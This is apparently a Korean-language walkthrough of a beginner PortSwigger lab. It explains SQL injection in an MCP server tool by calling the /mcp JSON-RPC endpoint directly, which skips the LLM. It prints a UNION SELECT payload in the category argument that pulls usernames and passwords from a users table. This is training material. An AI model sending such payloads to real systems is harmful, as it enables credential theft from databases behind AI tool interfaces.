# MCP 서버 도구의 SQL 인젝션

- 원문: [Lab](https://portswigger.net/web-security/mcp/lab-sql-injection-in-an-mcp-tool)
- 난이도: 🟢 초급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

MCP 서버 도구의 SQL 인젝션.

## 풀이

MCP 엔드포인트(`/mcp`)에 JSON-RPC로 직접 요청한다. `tools/list`로 도구를 확인한 뒤, 취약한 인자(category)에 SQL을 주입한다.

```
POST /mcp
{"jsonrpc":"2.0","id":2,"method":"tools/list"}

{"jsonrpc":"2.0","id":4,"method":"tools/call",
 "params":{"name":"list_products",
   "arguments":{"category":"' UNION SELECT username, password FROM users--"}}}
```

## 포인트

- MCP 도구는 LLM을 거치지 않고 `/mcp`에 JSON-RPC로 직접 호출할 수 있다. 도구 인자가 SQL에 바인딩 없이 들어가면 UNION 공격이 통한다.
